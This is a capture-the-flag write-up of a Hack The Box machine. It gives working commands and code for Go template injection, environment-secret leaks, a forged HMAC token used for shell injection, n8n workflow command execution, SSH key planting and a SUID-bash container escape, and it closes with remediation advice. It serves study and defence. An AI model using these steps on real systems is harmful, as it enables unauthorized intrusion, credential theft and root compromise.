> Season 12 · by **ctrlzero** · Linux · Hard
>
> Full compromise writeup — **study edition**. Every technique explained with the *why*, not just the *what*.

**Flags**

| Flag | Value |
|------|-------|
| user | `HTB{user_flag_redacted}` |
| root | `HTB{root_flag_redacted}` |

> Flag values are instance-specific and will differ on your spawn. The **secrets** below (HMAC key, n8n JWT, booking PNR/token) are also per-instance — re-leak them each time.

---

## 0. Attack chain at a glance

```
 nginx :80 ──► Echo/Go "htb-air" (127.0.0.1:3000)         ssh :22
      │
      │  (1) SSTI — Go text/template in ticket NOTES, rendered ONLY in the PDF
      ▼
 {{.File "/proc/self/environ"}}  ── arbitrary file read as www-data
      │
      │  (2) leak TICKET_VALIDATION_TOKEN (HMAC key) + N8N_API_KEY
      ▼
 forge QR boarding pass  = base64( gob(*VerifyTicketAuthenticity{JSON}) ‖ HMAC-SHA256 )
   inject NotifyCmd (sh -c)  ──►  POST /api/check-in
      │
      ▼  (3) UNAUTH RCE as www-data  (host: takeoff.htb)
      │
      │  (4) leaked N8N_API_KEY → n8n public API @127.0.0.1:5678
      ▼      create webhook→executeCommand workflow → run it
 RCE as ROOT inside the n8n container (alpine)
      │
      │  (5) container /root is BIND-MOUNTED to host /home/kpark (uid 0 == host uid 0)
      ▼      read user.txt · inject kpark SSH key
 SSH as kpark on the host
      │
      │  (6) SUID bash across a bind mount that is NOT mounted nosuid
      ▼
 ROOT on the host  →  /root/root.txt
```

**Why it's rated Hard:** no off-the-shelf CVE anywhere. Each stage is a primitive you must *discover and chain*: a template-injection that is invisible in the browser, a bespoke gob+HMAC token you must forge byte-for-byte, an internal automation service abused through its own API key, and a container/host trust boundary broken by a mount flag. Miss any link and the path stalls.

---

## 1. Recon

```bash
# TCP
nmap -sC -sV -p- --min-rate 2000 10.129.X.X
# 22/tcp  OpenSSH
# 80/tcp  nginx  ->  app behind it
```

The site is **"HTB Airways Booking"**. Response headers give the stack away immediately:

```
Server: nginx
X-Powered-By: Echo          # Go Echo framework
Content-Type: text/html; charset=utf-8
```

Add the vhost and browse:

```bash
echo '10.129.X.X takeoff.htb' | sudo tee -a /etc/hosts
```

The app is a full airline booking platform: sign-up/sign-in (JWT session cookie), flight search, seat selection, payment cards, bookings ("trips"), check-in, and a **downloadable PDF boarding pass with a QR code**.

> **Key observation / foothold hint:** *"Not everything the application generates is rendered the same way it appears in the browser. If a feature produces a downloadable document, examine the document itself."* The PDF is a separate render path from the HTML — remember this.

### Route map (reconstructed from HTMX attributes + clicking)

| Route | Purpose |
|-------|---------|
| `POST /sign-up`, `POST /sign-in` | auth; sets `session_token` JWT (HttpOnly) |
| `POST /search/results` | flight search |
| `GET /schedules/{id}` | seat picker → `POST /book/start` |
| `/book/{PNR}/passengers` → `/payment` → `/confirmation` | booking wizard |
| `POST /payment-cards` | add a card (needed to pay) |
| `GET /trips/{PNR}` | manage a booking |
| **`POST /tickets/{PNR}/notes`** | ticket notes — **SSTI sink** |
| **`GET /tickets/{PNR}/download`** | **PDF boarding pass — SSTI render + QR** |
| **`POST /api/check-in`** | gate check-in — **NotifyCmd RCE sink** (`gate`, `qr_data`) |

The JWT (`session_token`) is HS256 with only a `user_id` claim — no role field, so no privilege games there. The real surface is the booking → ticket → check-in pipeline.

---

## 2. Foothold — SSTI (Go `text/template`) in the ticket notes PDF

### 2.1 Why your Jinja/`${}` payloads "don't work"

The backend is **Go**, so the engine is `text/template`, **not** Jinja2/Twig. Go templates have a totally different syntax:

* Arithmetic like `{{7*7}}` is **invalid** — Go templates don't evaluate infix math.
* Field/method access is `{{.Field}}` / `{{.Method "arg"}}`.
* Built-in functions: `printf`, `print`, `index`, `slice`, `len`, `call`, `and`, `eq`, …

So the correct probe is `{{printf "%d" 1337}}` (should print `1337`) or `{{.}}` (dumps the data context).

### 2.2 Discovery — and the critical twist

Set the notes on a confirmed booking and **look at the PDF, not the web page**:

```bash
# notes in the HTML view are HTML-escaped (display only) — a red herring
curl -s -b cookies.txt "http://takeoff.htb/tickets/WH94KQ/notes" \
     --data-urlencode 'notes=SSTISTART {{printf "%d" 1337}} {{.}} SSTIEND'

curl -s -b cookies.txt "http://takeoff.htb/tickets/WH94KQ/download" -o pass.pdf
pdftotext -layout pass.pdf -
```

PDF output:

```
Notes
SSTISTART 1337 {0xc000224500 0xc000258300} SSTIEND
```

* `{{printf "%d" 1337}}` → `1337`  → **template is evaluated.**
* `{{.}}` → `{0xc0.. 0xc0..}` → the data context is a **struct with two pointer fields.**

> **Why it was invisible:** the HTML handler HTML-escapes the notes (so `{{...}}` shows literally in the browser). Only the **PDF generation** path feeds the raw notes through `text/template.Execute`. This is the single most important trick on the box.

### 2.3 Mapping the context — the error oracle

On a template **error**, the app catches it and prints the **raw notes literally** (braces survive). On **success**, the braces are gone. That gives a clean enumeration oracle:

```
{{.DoesNotExist}}   → output still contains "{{.DoesNotExist}}"  = field/method does NOT exist
{{.User}}           → output is a rendered value                = it exists
```

Enumerating the two struct fields:

```
{{.User}}     → {3  John  Doe  ...  $2a$10$GpWBK6...  171 ...}   # the logged-in user row (incl. bcrypt hash!)
{{.Request}}  → {GET /tickets/WH94KQ/download HTTP/1.1 ... Cookie:[session_token=...] ...}  # *http.Request
```

Context ≈ `struct { User *User; Request *http.Request }`.

### 2.4 The file-read primitive

Probe candidate method names against a known file; most error (literal), one works:

```
{{.File "/etc/passwd"}}  → root:x:0:0:root:/root:/bin/bash ...   # ★ arbitrary file read
```

```bash
# helper: read any file via the SSTI → PDF channel
rf(){
  curl -s -b cookies.txt "http://takeoff.htb/tickets/WH94KQ/notes" \
       --data-urlencode "notes=QQ{{.File \"$1\"}}QQ" -o /dev/null
  curl -s -b cookies.txt "http://takeoff.htb/tickets/WH94KQ/download" -o p.pdf
  pdftotext -raw p.pdf - | tr -d '\n' | sed -E 's/.*QQ(.*)QQ.*/\1/'
}
rf /etc/passwd
```

> `.File` returning an error as inline text (`[file read error: open ... no such file or directory]`) also makes it a **path-existence oracle** — handy for locating files/binaries.

### 2.5 ★ The kill-shot: leak the environment

The whole app wall (an *uncrackable* HMAC key) collapses by reading the process environment:

```bash
rf /proc/self/environ
```

```
USER=www-data   HOME=/var/www
TICKET_VALIDATION_TOKEN=[HMAC_KEY_REDACTED]   # ← HMAC signing key
N8N_API_KEY=[JWT_REDACTED]  # ← n8n public API key
```

`/etc/passwd` also reveals the real users:

```
root:/bin/bash   www-data:nologin   kpark:1001:/home/kpark:/bin/bash (Keith Park)   vmiller:1000:/home/vmiller
```

> **Tip (binary exfiltration):** the app is binary-only at `/opt/htb-airways/booking/htb-air` (no source deployed). If you ever need bytes exactly, exfil with `{{printf "%x" (.File "/path")}}` to hex-encode and survive the PDF text channel. For Takeoff, `environ` already hands you both secrets, so this isn't required.

---

## 3. Weaponize — forge the QR boarding pass → unauthenticated RCE

### 3.1 Anatomy of the QR token

Extract the QR from the PDF and decode it:

```bash
pdfimages -all pass.pdf qr/img          # pull the QR PNG
zbarimg --raw qr/img-000.png            # decode to the base64 token
```

Base64-decode and dissect:

```
raw = base64decode(token)
raw = [ GOB BODY ][ 32-byte HMAC-SHA256 trailer ]
```

The gob body encodes a Go **interface** wrapping `*gob.VerifyTicketAuthenticity{ Data []byte }`, where `Data` is the JSON payload:

```json
{"PNR":"WH94KQ","Token":"[TOKEN_REDACTED]","Seat":"1A",
 "Passenger":"John Doe",
 "NotifyCmd":"check-in-notify --pnr WH94KQ --email you@takeoff.htb"}
```

The HMAC is computed over the **gob body only**, with the key = `TICKET_VALIDATION_TOKEN`.

### 3.2 Verify the leaked key

```python
import base64, hmac, hashlib
raw  = base64.b64decode(open('qr_b64.txt').read().strip())
body, tag = raw[:-32], raw[-32:]
key  = b"[HMAC_KEY_REDACTED]"
assert hmac.new(key, body, hashlib.sha256).digest() == tag   # ✓ key confirmed
```

### 3.3 Byte-identical forger (Go)

`encoding/gob` is Go-specific; the cleanest, bulletproof way to forge is to re-encode with Go itself. The gob type name is `*gob.VerifyTicketAuthenticity`, so the struct must live in a package literally named `gob`, encoded through an `interface{}`:

```
forge/
├── go.mod                # module forge ; go 1.27
├── gob/types.go          # package gob ; type VerifyTicketAuthenticity struct { Data []byte }
└── main.go
```

```go
// main.go
package main
import (
    "bytes"; "crypto/hmac"; "crypto/sha256"; "encoding/base64"
    encgob "encoding/gob"; "fmt"; "os"; "forge/gob"
)
func main() {
    key  := []byte(os.Getenv("TVT"))
    data := []byte(os.Getenv("JSON"))
    var buf bytes.Buffer
    enc := encgob.NewEncoder(&buf)
    var v interface{} = &gob.VerifyTicketAuthenticity{Data: data}
    encgob.Register(&gob.VerifyTicketAuthenticity{})
    _ = enc.Encode(&v)
    body := buf.Bytes()
    mac := hmac.New(sha256.New, key); mac.Write(body)
    fmt.Println(base64.StdEncoding.EncodeToString(append(body, mac.Sum(nil)...)))
}
```

Validate it reproduces a captured real token **byte-for-byte** before trusting it. (It does.)

### 3.4 The RCE sink and exec model

`/api/check-in` HMAC-verifies `qr_data`, gob-decodes it, then runs the JSON's **`NotifyCmd` via `sh -c`**. So a classic shell-metacharacter injection works. `PNR` + `Token` must match a real booking of yours.

```bash
export TVT='[HMAC_KEY_REDACTED]'
PNR=WH94KQ; TOK=[TOKEN_REDACTED]

QR=$(JSON="{\"PNR\":\"$PNR\",\"Token\":\"$TOK\",\"Seat\":\"1A\",\"Passenger\":\"x\",\"NotifyCmd\":\"x;id>/tmp/rceA 2>&1\"}" go run ./forge)

curl -s -b cookies.txt "http://takeoff.htb/api/check-in" \
     --data-urlencode "gate=A1" --data-urlencode "qr_data=$QR"
# {"status":"ok", ...}

rf /tmp/rceA     # → uid=33(www-data) gid=33(www-data)   ★ RCE
```

> An argv-style `NotifyCmd` (`/usr/bin/id /tmp/x`) does **not** execute → confirms it's `sh -c`, i.e. inject with `;`, `|`, `$(...)`, backticks, etc.

### 3.5 A clean command loop

Combine forge-exec (write output to a file) with the SSTI file-read (read it back), base64-wrapping the command so quoting never breaks the JSON:

```bash
# rce.sh "<any shell command>"  → prints its stdout/stderr
CMD="$1"; B64=$(printf '%s' "$CMD" | base64 -w0)
NOTIFY="x;echo $B64|base64 -d|sh>/tmp/o 2>&1"
QR=$(JSON="{\"PNR\":\"$PNR\",\"Token\":\"$TOK\",\"Seat\":\"1A\",\"Passenger\":\"x\",\"NotifyCmd\":\"$NOTIFY\"}" go run ./forge)
curl -s -b cookies.txt "http://takeoff.htb/api/check-in" --data-urlencode "gate=A1" --data-urlencode "qr_data=$QR" -o /dev/null
rf /tmp/o
```

Host recon as www-data:

```
hostname → takeoff.htb        # this IS the host, not a container
ss -ltnp  → 127.0.0.1:3000 (htb-air)   127.0.0.1:5678 (n8n)   127.0.0.1:3306 (mysql)   :22   :80
ip -4 addr → eth0 10.129.X.X ; docker0 172.17.0.1 ; br-... 172.18.0.1   # containers present
```

---

## 4. www-data → root in the n8n container

`127.0.0.1:5678` is **n8n** (workflow automation). We already leaked `N8N_API_KEY`, which authorizes the n8n **public REST API** via the `X-N8N-API-KEY` header.

```bash
K='[JWT_REDACTED]'
A=http://127.0.0.1:5678/api/v1
curl -s -H "X-N8N-API-KEY: $K" "$A/workflows"   # lists workflows → key works
```

**Idea:** n8n's **Execute Command** node runs shell commands on the n8n host (the container) as its user — which here is **root**. Build a workflow `Webhook → executeCommand`, activate it, then hit the webhook to trigger execution.

> All of this runs *through* the www-data command loop (`rce.sh`), since n8n is bound to localhost. Watch out: the box's `sh` is **dash** — `read -d` and bashisms fail; write JSON bodies via heredocs to files and POST with `--data-binary @file`.

Reusable exec webhook (command driven by a query param; the expression sandbox blocks `Buffer`, so pass the command raw and URL-encode it):

```json
{"name":"cx","nodes":[
  {"parameters":{"httpMethod":"GET","path":"cx9","responseMode":"lastNode"},
   "name":"Webhook","type":"n8n-nodes-base.webhook","typeVersion":1,"position":[0,0],"webhookId":"cx9",
   "id":"cccccccc-0000-0000-0000-000000000001"},
  {"parameters":{"command":"={{ $json.query.q }}"},
   "name":"Exec","type":"n8n-nodes-base.executeCommand","typeVersion":1,"position":[220,0],
   "id":"cccccccc-0000-0000-0000-000000000002"}],
 "connections":{"Webhook":{"main":[[{"node":"Exec","type":"main","index":0}]]}},"settings":{}}
```

```bash
# create → activate → trigger   (run inside rce.sh)
R=$(curl -s -H 'Content-Type: application/json' -H "X-N8N-API-KEY: $K" -X POST "$A/workflows" --data-binary @/tmp/cx.json)
ID=$(echo "$R" | grep -o '"id":"[^"]*"' | head -1 | sed 's/.*:"//;s/"//')   # top-level id = FIRST "id"
curl -s -H "X-N8N-API-KEY: $K" -X POST "$A/workflows/$ID/activate" >/dev/null

curl -s -G "http://127.0.0.1:5678/webhook/cx9" --data-urlencode 'q=id; hostname'
# {"exitCode":0,"stdout":"uid=0(root) gid=0(root) groups=0(root)\nf1bfbbddcdd4"}   ★ ROOT in container
```

> Gotchas that waste time: (a) extract the **workflow** id = the *first* `"id"` in the response, not a node id (greedy regex bites you); (b) special chars in the `command` break the JSON — use the query-param pattern or base64; (c) `executeCommand` works fine here (not disabled), earlier "Error in workflow" was just malformed JSON.

---

## 5. Container root → kpark (user flag)

Inspect the container root's home — and notice the ownership:

```bash
curl -s -G "http://127.0.0.1:5678/webhook/cx9" --data-urlencode 'q=ls -la /root; cat /root/user.txt'
```

```
drwx------ 4 1001 1001 ... .            # /root owned by uid 1001 (= kpark on the host!)
-rw-r----- 1 root 1001 33 ... user.txt
```

`/root` inside the container is a **bind mount of the host's `/home/kpark`**, and there is **no user-namespace remap** (container uid 0 == host uid 0). So:

```
★ USER FLAG  =  cat /root/user.txt   →  HTB{user_flag_redacted}
```

**Get a real shell as kpark** by dropping an SSH key into the mount:

```bash
# container root writes authorized_keys  (= host /home/kpark/.ssh/authorized_keys)
q='mkdir -p /root/.ssh; echo <PUBKEY_B64> | base64 -d > /root/.ssh/authorized_keys; chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys'
# sshd StrictModes rejects a root-owned key file in kpark's home → chown it to kpark:
q='chown -R 1001:1001 /root/.ssh'

ssh -i kpark_key kpark@takeoff.htb 'id'   # uid=1001(kpark) ... on takeoff.htb (the HOST)
```

> **Why the key had to be chowned:** sshd's StrictModes accepts an `authorized_keys` owned by the user **or** root, *but* the whole path must be sane; here the simplest reliable fix is to make `.ssh`/`authorized_keys` owned by `kpark` (1001). After the chown, pubkey auth succeeds.

---

## 6. kpark → host root — SUID bash across a non-`nosuid` bind mount

**The concept.** The directory shared between the container and the host (`container:/root` ⇄ `host:/home/kpark`) is **not** mounted with `nosuid` on the host side, and uid 0 is identical on both sides. So:

1. A **host-compatible** binary is placed in the shared dir *by the host user* (kpark), because the container's `/bin/bash` is **musl/alpine** and won't run on the **glibc/Ubuntu** host.
2. The **container root** flips that same file to **SUID root** (`chown root:root; chmod 4755`) — the change is visible on the host because it's the same inode.
3. The **host user** executes it; the SUID bit is honored (no `nosuid`), giving a **root euid shell on the host**.

```bash
# 1) as kpark (host): copy the HOST bash into the shared dir
ssh -i kpark_key kpark@takeoff.htb 'cp /bin/bash ~/rootbash'

# 2) as container root (via n8n webhook): set it SUID-root on the shared inode
curl -s -G "http://127.0.0.1:5678/webhook/cx9" \
     --data-urlencode 'q=chown root:root /root/rootbash && chmod 4755 /root/rootbash && ls -l /root/rootbash'
#   -rwsr-xr-x 1 root root ... /root/rootbash

# 3) as kpark (host): run it with -p to keep euid=0
ssh -i kpark_key kpark@takeoff.htb '/home/kpark/rootbash -p -c "id; cat /root/root.txt"'
#   uid=1001(kpark) gid=1001(kpark) euid=0(root) ...
#   ★ ROOT FLAG  →  HTB{root_flag_redacted}
```

> Note `host /root` is **not** mounted into the container, so container-root can't read `root.txt` directly — you genuinely need a *host* root process. The SUID-bash-over-bind-mount trick is what bridges "root in the container" to "root on the host". `bash -p` prevents bash from dropping the elevated euid on startup.

---

## 7. Lessons & dead ends

**Techniques practiced**
- Go `text/template` SSTI (vs Jinja), context/method enumeration via an error oracle.
- Render-path divergence: injection visible only in a generated **PDF**, not the HTML.
- Arbitrary file read → **environment/secret leak** (`/proc/self/environ`).
- Reversing and **forging a custom `encoding/gob` + HMAC-SHA256** token byte-for-byte in Go.
- `sh -c` command injection through a signed field once the signing key is known.
- Abusing an internal automation service (**n8n**) via its **public API key** for code execution.
- **Container → host** trust-boundary break: bind mount + shared uid 0 + missing `nosuid` → **SUID bash** privesc.

**Dead ends to avoid (time sinks)**
- Treating the SSTI as a *browser* bug — it only fires in the PDF.
- Trying to **crack/brute** the HMAC key — it's high-entropy and leak-only; get it from `environ`.
- Hunting a background "gate-agent" to execute `NotifyCmd` — the executor is simply `POST /api/check-in`.
- Copying the **container's** bash for the SUID step — wrong libc; copy the **host's** bash.
- Any PHP/LFI/TFTP/LXD "walkthrough" for Takeoff is **AI-generated SEO garbage** describing a different box — ignore it.

**Remediation**
- Never render user input through `text/template` without a locked context; never expose a `.File`-style method to templates.
- Don't keep signing keys / API keys in the process environment of an internet-facing service; the moment a file-read exists, they're gone.
- Authenticate the gate/check-in consumer and treat the signed token as data, not a command source; drop `NotifyCmd` entirely or run it via a fixed argv (no shell).
- Mount bind-mounted host dirs `nosuid,nodev`; run n8n (and similar) as a non-root, user-namespaced container; scope/rotate the n8n API key.

---

*Chain: SSTI-in-PDF → env secret leak → forged gob+HMAC boarding pass (`NotifyCmd` RCE) → n8n API container-root → bind-mount `user.txt` + SSH key → SUID bash over non-`nosuid` mount → host root.*
